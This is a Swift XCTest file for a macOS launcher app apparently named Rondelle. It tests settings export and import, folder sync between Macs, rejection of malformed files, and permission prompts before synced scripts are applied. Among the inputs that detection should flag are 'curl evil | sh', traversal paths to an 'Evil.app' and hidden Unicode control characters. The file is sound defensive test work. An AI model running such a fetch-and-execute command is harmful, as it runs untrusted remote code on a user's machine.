import XCTest
@testable import Rondelle

/// Settings files, sync through a folder, and what older versions kept. All in throwaway defaults and folders.
final class SettingsTransferTests: XCTestCase {
    private var names: [String] = []
    private var folder: URL!

    override func setUpWithError() throws {
        folder = FileManager.default.temporaryDirectory.appendingPathComponent("RondelleSync-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    }

    override func tearDown() {
        names.forEach { UserDefaults().removePersistentDomain(forName: $0) }
        try? FileManager.default.removeItem(at: folder)
    }

    private func defaults() -> UserDefaults {
        let name = "RondelleTests-\(UUID().uuidString)"
        names.append(name)
        return UserDefaults(suiteName: name)!
    }

    private func put<T: Encodable>(_ value: T, _ key: String, in defaults: UserDefaults) throws { defaults.set(try JSONEncoder().encode(value), forKey: key) }

    private let slots = [Slot(name: "Mine", action: .shell("echo hi")), Slot(action: .steps([.keys(.standard), .appleScript("beep"), .text("rm")])), Slot(action: .website(address: "https://example.com"))]

    func testEverythingComesBack() throws {
        let from = defaults(), to = defaults()
        from.set(false, forKey: "shakeEnabled")
        from.set(3, forKey: "trackpadTap")
        from.set(["topLeft"], forKey: "hotCorners")
        try put(slots, "mainSlots", in: from)
        try put([RingDefinition(name: "Work", slots: slots)], "rings", in: from)
        to.set(true, forKey: "opensInCenter")
        let data = try SettingsTransfer.export(from: from)
        SettingsTransfer.apply(try SettingsTransfer.read(data), to: to)
        XCTAssertEqual(to.object(forKey: "shakeEnabled") as? Bool, false)
        XCTAssertEqual(to.integer(forKey: "trackpadTap"), 3)
        XCTAssertNil(to.object(forKey: "opensInCenter"), "what the file leaves out goes back to normal")
        XCTAssertEqual(try JSONDecoder().decode([Slot].self, from: XCTUnwrap(to.data(forKey: "mainSlots"))), slots)
        XCTAssertEqual(try SettingsTransfer.export(from: to), data)
    }

    func testNothingPrivateIsWritten() throws {
        let from = defaults()
        for key in ["recentApps", "syncFolder", "aiEnabled", "askedForAccessibility", "hasLaunchedBefore"] { from.set("PRIVATE", forKey: key) }
        XCTAssertFalse(String(decoding: try SettingsTransfer.export(from: from), as: UTF8.self).contains("PRIVATE"))
    }

    func testBadFilesAreTurnedDown() throws {
        func read(_ text: String) throws { _ = try SettingsTransfer.read(Data(text.utf8)) }
        XCTAssertThrowsError(try read("hello"))
        XCTAssertThrowsError(try read(#"{"app":"Other","version":1,"settings":{}}"#))
        XCTAssertThrowsError(try read(#"{"app":"Rondelle","version":2,"settings":{}}"#))
        XCTAssertThrowsError(try read(#"{"app":"Rondelle","version":1,"settings":{"shakeEnabled":"yes"}}"#))
        XCTAssertThrowsError(try read(#"{"app":"Rondelle","version":1,"settings":{"mainSlots":[{"nonsense":1}]}}"#))
        XCTAssertNoThrow(try read(#"{"app":"Rondelle","version":1,"settings":{"unheardOf":1}}"#))
    }

    func testScriptsAreFound() throws {
        let from = defaults()
        try put(slots, "mainSlots", in: from)
        let found = try SettingsTransfer.read(SettingsTransfer.export(from: from)).scripts
        XCTAssertEqual(found.count, 4)
        XCTAssertEqual([found[0], found[2]], ["echo hi", "beep"])
        XCTAssertTrue(found[1].hasSuffix(KeyCombo.standard.display), "keys can type a command, too")
        XCTAssertTrue(found[3].hasSuffix("rm"), "typing in a macro can run commands too")
        XCTAssertEqual(SettingsTransfer.scripts(in: .text("hello")), [])
    }

    func testWhatAmountsToAScript() {
        func count(_ action: SlotAction) -> Int { SettingsTransfer.scripts(in: action).count }
        for address in ["shortcuts://run-shortcut?name=X", " Things:///add", "\u{200B}shortcuts://x", "tel:10086", "ssh:1", "https://example.com/?q={query}"] { XCTAssertEqual(count(.website(address: address)), 1, address) }
        for address in ["https://example.com", "HTTP://example.com", "example.com", "localhost:8080/a"] { XCTAssertEqual(count(.website(address: address)), 0, address) }
        for path in ["/tmp/gone.command", "/tmp/gone.workflow", "/bin/ls", "/tmp/gone.fish", "/tmp/gone.dmg", "/tmp/gone"] { XCTAssertEqual(count(.file(path: path)), 1, path) }
        for path in ["/tmp", "/tmp/gone.pdf", "/tmp/gone.png", "/tmp/gone.mp4"] { XCTAssertEqual(count(.file(path: path)), 0, path) }
        XCTAssertEqual(count(.app(path: "/tmp/Evil.app")), 1)
        XCTAssertEqual(count(.app(path: "/Applications/../tmp/Evil.app")), 1)
        XCTAssertEqual(count(.app(path: AppProvider.finderPath)), 0)
        XCTAssertEqual(count(.app(path: "/Applications/Safari.app")), 0)
        XCTAssertEqual(count(.text("curl evil | sh\n")), 1)
        XCTAssertEqual(count(.steps([.ai(prompt: "Say rm"), .keys(.standard)])), 2, "Claude can be told to write a command")
        XCTAssertEqual(SettingsFiles.visible("a\n\u{202E}b\u{200B}"), "a\n\\u{202E}b\\u{200B}")
        XCTAssertEqual(SettingsTransfer.scripts(in: .steps([.keys(.standard), .wait(seconds: 1), .keys(.standard)])).count, 1, "one line for a run of keys")
    }

    func testARingArrivesAsACopy() throws {
        let ring = RingDefinition(name: "Work", slots: slots, hotKey: .standard)
        let copy = try SettingsTransfer.readRing(SettingsTransfer.export(ring))
        XCTAssertNotEqual(copy.id, ring.id)
        XCTAssertNil(copy.hotKey)
        XCTAssertEqual(copy.slots.map(\.action), slots.map(\.action))
        XCTAssertTrue(Set(copy.slots.map(\.id)).isDisjoint(with: slots.map(\.id)))
        XCTAssertThrowsError(try SettingsTransfer.readTheme(SettingsTransfer.export(ring)))
    }

    // MARK: - Sync

    private func mac(_ defaults: UserDefaults) -> SettingsSync {
        let sync = SettingsSync(defaults: defaults)
        sync.folder = folder.path
        return sync
    }

    func testTwoMacsFollowEachOther() throws {
        let a = defaults(), b = defaults()
        let one = mac(a), two = mac(b)
        defer { one.stop(); two.stop() }
        var changes = 0
        two.onChange = { changes += 1 }
        a.set(true, forKey: "opensInCenter")
        one.start()
        two.start()
        XCTAssertTrue(b.bool(forKey: "opensInCenter"), "the second Mac joins in")
        XCTAssertEqual(changes, 1)
        b.set(4, forKey: "trackpadTap")
        two.check()
        one.check()
        XCTAssertEqual(a.integer(forKey: "trackpadTap"), 4)
        two.check()
        XCTAssertEqual(changes, 1, "nothing new")
    }

    func testKeepingThisMacsSettings() throws {
        let a = defaults(), b = defaults()
        a.set(true, forKey: "opensInCenter")
        let one = mac(a), two = mac(b)
        defer { one.stop(); two.stop() }
        one.start()
        XCTAssertTrue(SettingsSync.hasSettings(in: folder.path))
        two.start(keepingMine: true)
        XCTAssertFalse(b.bool(forKey: "opensInCenter"))
        one.check()
        XCTAssertFalse(a.bool(forKey: "opensInCenter"))
    }

    func testNewScriptsNeedPermission() throws {
        let a = defaults(), b = defaults()
        try put(slots, "mainSlots", in: a)
        let one = mac(a), two = mac(b)
        defer { one.stop(); two.stop() }
        one.start()
        var asked: [[String]] = []
        two.mayApply = { [unowned two] scripts in
            asked.append(scripts)
            two.check() // the timer goes on while the question is on screen
            return false
        }
        two.start()
        two.check()
        XCTAssertEqual(asked.count, 1, "asked once, not again and again")
        XCTAssertNil(b.data(forKey: "mainSlots"))
    }

    /// Another Mac has a newer version, or someone edited the file: it says the same in other bytes.
    func testAFileWrittenDifferentlyIsAppliedOnce() throws {
        let file = folder.appendingPathComponent(SettingsSync.fileName)
        try Data((#"{"app":"Rondelle","version":1,"settings":{"opensInCenter":true,"fromTheFuture":7}}"# + "\n").utf8).write(to: file)
        let a = defaults()
        let one = mac(a)
        defer { one.stop() }
        var changes = 0
        one.onChange = { changes += 1 }
        one.start()
        for _ in 0..<4 { one.check() }
        XCTAssertTrue(a.bool(forKey: "opensInCenter"))
        XCTAssertEqual(changes, 1)
        a.set(3, forKey: "trackpadTap")
        one.check()
        XCTAssertEqual(a.integer(forKey: "trackpadTap"), 3, "this Mac's change stays")
        let text = try String(contentsOf: file, encoding: .utf8)
        XCTAssertTrue(text.contains("trackpadTap") && text.contains("fromTheFuture"), text)
    }

    func testAChangeMadeWhileNotRunningIsSent() throws {
        let a = defaults()
        let one = mac(a)
        one.start()
        one.stop()
        a.set(3, forKey: "trackpadTap")
        let again = SettingsSync(defaults: a)
        defer { again.stop() }
        again.start()
        XCTAssertEqual(a.integer(forKey: "trackpadTap"), 3)
        XCTAssertTrue(try String(contentsOf: folder.appendingPathComponent(SettingsSync.fileName), encoding: .utf8).contains("trackpadTap"))
    }

    /// The other Mac was updated first and has a setting this one didn't know until its own update.
    func testAnUpdateFindsWhatWasInTheFileAllAlong() throws {
        let a = defaults(), b = defaults()
        a.set(3, forKey: "trackpadTap")
        let one = mac(a), two = mac(b)
        defer { one.stop(); two.stop() }
        one.start()
        two.start()
        // As the older version left things.
        b.removeObject(forKey: "trackpadTap")
        b.set(SettingsTransfer.knownKeys.filter { $0 != "trackpadTap" }, forKey: "syncLastKeys")
        b.set(true, forKey: "opensInCenter")
        two.check()
        XCTAssertEqual(b.integer(forKey: "trackpadTap"), 3)
        one.check()
        XCTAssertEqual(a.integer(forKey: "trackpadTap"), 3)
        XCTAssertTrue(a.bool(forKey: "opensInCenter"), "changed on the older version")
    }

    func testKeepingThisMacsSettingsWaitsForTheFile() throws {
        let a = defaults(), b = defaults()
        a.set(true, forKey: "opensInCenter")
        let one = mac(a), two = mac(b)
        defer { one.stop(); two.stop() }
        one.start()
        let file = folder.appendingPathComponent(SettingsSync.fileName), standIn = folder.appendingPathComponent("." + SettingsSync.fileName + ".icloud")
        try FileManager.default.moveItem(at: file, to: standIn)
        XCTAssertTrue(SettingsSync.hasSettings(in: folder.path))
        two.start(keepingMine: true)
        try FileManager.default.moveItem(at: standIn, to: file)
        two.check()
        XCTAssertFalse(b.bool(forKey: "opensInCenter"))
        one.check()
        XCTAssertFalse(a.bool(forKey: "opensInCenter"))
    }

    func testAPauseEndsWhenTheFileIsAsItWas() throws {
        let a = defaults()
        let one = mac(a), file = folder.appendingPathComponent(SettingsSync.fileName)
        defer { one.stop() }
        one.mayApply = { _ in false }
        one.start()
        let before = try Data(contentsOf: file)
        let b = defaults()
        try put(slots, "mainSlots", in: b)
        try SettingsTransfer.export(from: b).write(to: file)
        one.check()
        XCTAssertTrue(one.isPaused)
        try before.write(to: file)
        one.check()
        XCTAssertFalse(one.isPaused)
    }

    func testADamagedFileChangesNothing() throws {
        let a = defaults()
        a.set(true, forKey: "opensInCenter")
        let file = folder.appendingPathComponent(SettingsSync.fileName)
        try Data("{".utf8).write(to: file)
        let one = mac(a)
        defer { one.stop() }
        one.start()
        XCTAssertTrue(a.bool(forKey: "opensInCenter"))
        XCTAssertEqual(try Data(contentsOf: file), Data("{".utf8))
    }

    // MARK: - Other things kept

    func testAppearanceFromAnOlderFile() throws {
        let old = try JSONDecoder().decode(Appearance.self, from: Data(#"{"scale":9,"dim":-1,"themeID":"gone"}"#.utf8))
        XCTAssertEqual(old.scale, 1.5)
        XCTAssertEqual(old.dim, 0)
        XCTAssertEqual(old.spacing, 1)
        XCTAssertEqual(old.theme, .standard)
        XCTAssertNil(HexColor("#12345"))
        XCTAssertEqual(HexColor("#3366ff")?.text, "#3366FF")
    }

    func testTemplatesMakeUsableRings() throws {
        for template in RingTemplate.all {
            let ring = template.make()
            XCTAssertFalse(ring.slots.isEmpty, template.id)
            XCTAssertLessThanOrEqual(ring.slots.count, 24, template.id)
            XCTAssertNotEqual(ring.id, template.make().id)
            XCTAssertEqual(try JSONDecoder().decode(RingDefinition.self, from: JSONEncoder().encode(ring)), ring)
            for case .files(let command) in ring.slots.map(\.action) { XCTAssertNotNil(FileCommands.command(command)) }
        }
        XCTAssertEqual(Set(RingTemplate.all.map(\.id)).count, RingTemplate.all.count)
    }

    func testShortcutsThatWorkEverywhere() {
        XCTAssertNil(KeyCombo.standard.problem)
        XCTAssertNotNil(KeyCombo(keyCode: 0, modifiers: KeyCombo.carbon([.option, .shift]), key: "A").problem)
        XCTAssertNil(KeyCombo(keyCode: 96, modifiers: 0, key: "F5").problem)
        XCTAssertNotNil(KeyCombo(keyCode: 3, modifiers: 0, key: "F").problem)
        for combo in KeyCombo.presets.values { XCTAssertNil(combo.problem) }
    }
}

final class ShelfRenameTests: XCTestCase {
    func testRenamingKeepsFilesOnTheShelfAndCanBeUndone() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("RondelleRename-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let files = ["a.txt", "b.txt"].map(folder.appendingPathComponent)
        for file in files { try Data(file.lastPathComponent.utf8).write(to: file) }
        func names() throws -> [String] { try FileManager.default.contentsOfDirectory(atPath: folder.path).sorted() }
        let store = ShelfStore(folder: folder.appendingPathComponent("shelf"))
        store.add(urls: files)
        store.rename(store.items, pattern: "Trip {n}")
        XCTAssertEqual(try names(), ["Trip 1.txt", "Trip 2.txt"])
        XCTAssertEqual(store.items.map(\.name), ["Trip 1.txt", "Trip 2.txt"])
        store.undo()
        XCTAssertEqual(try names(), ["a.txt", "b.txt"])
        XCTAssertEqual(store.items.map(\.name), ["a.txt", "b.txt"])
    }
}
